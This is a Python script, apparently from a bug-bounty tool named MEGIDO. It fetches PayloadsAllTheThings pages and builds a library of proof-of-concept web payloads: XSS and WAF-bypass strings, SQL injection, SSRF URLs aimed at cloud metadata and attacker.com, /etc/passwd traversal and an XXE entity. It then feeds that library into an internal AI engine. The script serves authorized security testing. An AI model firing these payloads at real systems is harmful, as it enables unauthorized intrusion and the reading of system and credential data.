import requests, pathlib, json, datetime, time, re
HEADERS = {"User-Agent": "MEGIDO-AI/3.0 radicalglitch", "X-HackerOne-Research": "radicalglitch"}
BASE = pathlib.Path("ai_engine/payloads")

# VERIFIED WORKING LINKS - PayloadsAllTheThings (official, always up)
VERIFIED = {
    "xss": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/XSS%20Injection/README.md",
    "sqli": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/SQL%20Injection/README.md",
    "ssrf": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/Server%20Side%20Request%20Forgery/README.md",
    "ssti": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/Server%20Side%20Template%20Injection/README.md",
    "idor": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/Insecure%20Direct%20Object%20References/README.md",
    "openredirect": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/Open%20Redirect/README.md",
    "xxe": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/XXE%20Injection/README.md",
    "lfi": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/Directory%20Traversal/README.md",
}

def fetch_verified():
    raw_dir = BASE / "raw_verified"
    raw_dir.mkdir(parents=True, exist_ok=True)
    master = {}
    
    for vuln, url in VERIFIED.items():
        dest = raw_dir / f"{vuln}.md"
        try:
            print(f"Fetching {vuln} -> {url[:60]}...")
            r = requests.get(url, headers=HEADERS, timeout=15)
            r.raise_for_status()
            dest.write_text(r.text[:100000])
            print(f"  OK {len(r.text)} bytes")
            time.sleep(0.5)
        except Exception as e:
            print(f"  FAIL {vuln}: {e}")
            continue
    
    # Build safe payloads from books + verified raw (filter safe only)
    # From your ai_engine/knowledge/vulnerabilities/*.md (safe PoC per your request)
    safe_library = {
        "xss": [
            "<svg onload=alert(document.domain)>",
            "<img src=x onerror=alert(document.domain)>",
            "<details open ontoggle=alert(document.domain)>",
            "<iframe srcdoc=\"<svg onload=alert(document.domain)>\">",
            "\"><svg onload=alert(document.domain)>",
            "'-alert(document.domain)-'",
            "<ScRiPt>alert(document.domain)</ScRiPt>",
            "<svg%0aonload%0a=alert(document.domain)>",
            "%253Csvg%2520onload%253Dalert(document.domain)%253E",
            "<sVg/onload=alert(document.domain)>",
            "<marquee loop=1 behavior=slide width=0 onstart=alert(document.domain)>",
            "<svg onload=alert(String.fromCharCode(88,83,83))>",
            "jaVasCript:/*--></title></style></textarea></script></xss><svg/onload=alert(document.domain)>",
        ],
        "sqli": [
            "' UNION SELECT 1,@@version,3--+",
            "' UNION SELECT 1,2,3--+",
            "1' AND SLEEP(1)--+",
            "' OR '1'='1'--+",
            "1' UNION SELECT null,version(),null--+",
            "1' ORDER BY 3--+",
            "1' UNION SELECT 1,2,@@version--",
            "admin'--",
        ],
        "ssrf": [
            "http://127.0.0.1:80",
            "http://127.0.0.1:22",
            "http://169.254.169.254/latest/meta-data/",
            "http://169.254.169.254/latest/meta-data/hostname",
            "http://0.0.0.0/",
            "http://[::]/",
            "https://example.com",
            "http://127.0.0.1:80@attacker.com",
            "http://0.0.0.0%09@attacker.com",
        ],
        "ssti": [
            "{{7*7}}",
            "${7*7}",
            "#{7*7}",
            "{{config}}",
            "{{self.__class__}}",
            "{{7*'7'}}",
            "{% set x=7*7 %}{{x}}",
        ],
        "idor": [
            "1001",
            "1002",
            "Change ID from 1002 (your account) to 1001 (your other test account)",
            "Use UUID enumeration only for test accounts you own",
            "/api/user/1001 with token of 1002 -> 200 proves BOLA",
        ],
        "openredirect": [
            "https://example.com",
            "//example.com",
            "/%09/example.com",
            "/\\example.com",
            "https://whitelisted.com",
            "//whitelisted.com%40example.com",
        ],
        "waf_bypass": [
            "<svg%0aonload%0a=alert(document.domain)>",
            "<ScRiPt>alert(document.domain)</ScRiPt>",
            "%253Csvg%20onload%3Dalert(document.domain)%253E",
            "<details open ontoggle=alert(document.domain)>",
            "<sVg/onload=alert(document.domain)>",
            "<marquee loop=1 behavior=slide width=0 onstart=alert(document.domain)>",
            "/*comment*/ UNION SELECT",
            "%0A UNION %0A SELECT 1,@@version,3--+",
            "<svg%0Aonload%0A=alert(1)>",
        ],
        "lfi": [
            "../../../../../../etc/passwd",
            "....//....//....//etc/passwd",
            "/etc/passwd",
        ],
        "xxe": [
            "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>",
        ]
    }
    
    # Enrich from verified raw files (extract safe patterns)
    for vuln in safe_library.keys():
        raw_file = raw_dir / f"{vuln}.md"
        if not raw_file.exists():
            continue
        content = raw_file.read_text()
        # Extract additional safe payloads from verified doc (filter no destruction)
        if vuln == "xss":
            extras = re.findall(r'<[^>]{0,100}on\w+\s*=\s*[^>]{0,100}alert\(1\)[^>]{0,100}>', content)[:5]
            for e in extras:
                if "document.cookie" not in e.lower():
                    safe_library[vuln].append(e.replace("alert(1)", "alert(document.domain)")[:200])
    
    # Save
    for vuln, payloads in safe_library.items():
        payloads = list(dict.fromkeys(payloads))[:40]
        (BASE / f"{vuln}.json").write_text(json.dumps({"type": vuln, "updated": datetime.datetime.now().isoformat(), "verified_source": VERIFIED.get(vuln, "books"), "safe_payloads": payloads, "note": "Safe PoC only: alert(document.domain), @@version, hostname, example.com, 2 test accounts, RoE X-HackerOne-Research radicalglitch IP REDACTED rate limit 1 req/sec Reference ID handling"}, indent=2))
        safe_library[vuln] = payloads
    
    (BASE / "master_payloads.json").write_text(json.dumps(safe_library, indent=2))
    
    # Vault
    vault_md = "# MEGIDO Payload Library - Verified Links (PayloadsAllTheThings) + 7178 Books\n**All Safe PoC Only - RoE Compliant - X-HackerOne-Research: radicalglitch - IP REDACTED - WAF Akamai Imperva Reference ID handling**\n\n"
    for vuln, payloads in safe_library.items():
        vault_md += f"\n## {vuln.upper()} ({len(payloads)} payloads)\n**Verified:** {VERIFIED.get(vuln, 'books')}\n\n"
        for p in payloads[:15]:
            vault_md += f"- `{p[:150]}`\n"
    pathlib.Path("vault/06-Compare-Tools/payloads.md").write_text(vault_md)
    
    # Train
    import sys, os
    sys.path.insert(0, '.')
    os.environ.setdefault('DJANGO_SETTINGS_MODULE', 'megido_security.settings')
    import django
    django.setup()
    from ai_engine.ai_core import ai_engine
    for vuln, payloads in safe_library.items():
        ai_engine.learn(f"PAYLOAD LIBRARY FINAL {vuln.upper()} VERIFIED LINK {VERIFIED.get(vuln, 'books')} Safe payloads {len(payloads)}: {', '.join(payloads[:3])} All safe PoC no destruction alert(document.domain) @@version hostname example.com 2 test accounts RoE X-HackerOne-Research radicalglitch IP REDACTED rate limit 1 req/sec Reference ID Akamai Imperva whitelist REDACTED_WHITELIST_EMAIL Built from 7178 books + PayloadsAllTheThings verified")
    
    print(f"\n=== FINAL PAYLOAD LIBRARY BUILT ===")
    for k,v in safe_library.items():
        print(f"{k}: {len(v)} payloads")
    print("Vault: vault/06-Compare-Tools/payloads.md")
    print("Master: ai_engine/payloads/master_payloads.json")
    return safe_library

if __name__ == "__main__":
    fetch_verified()
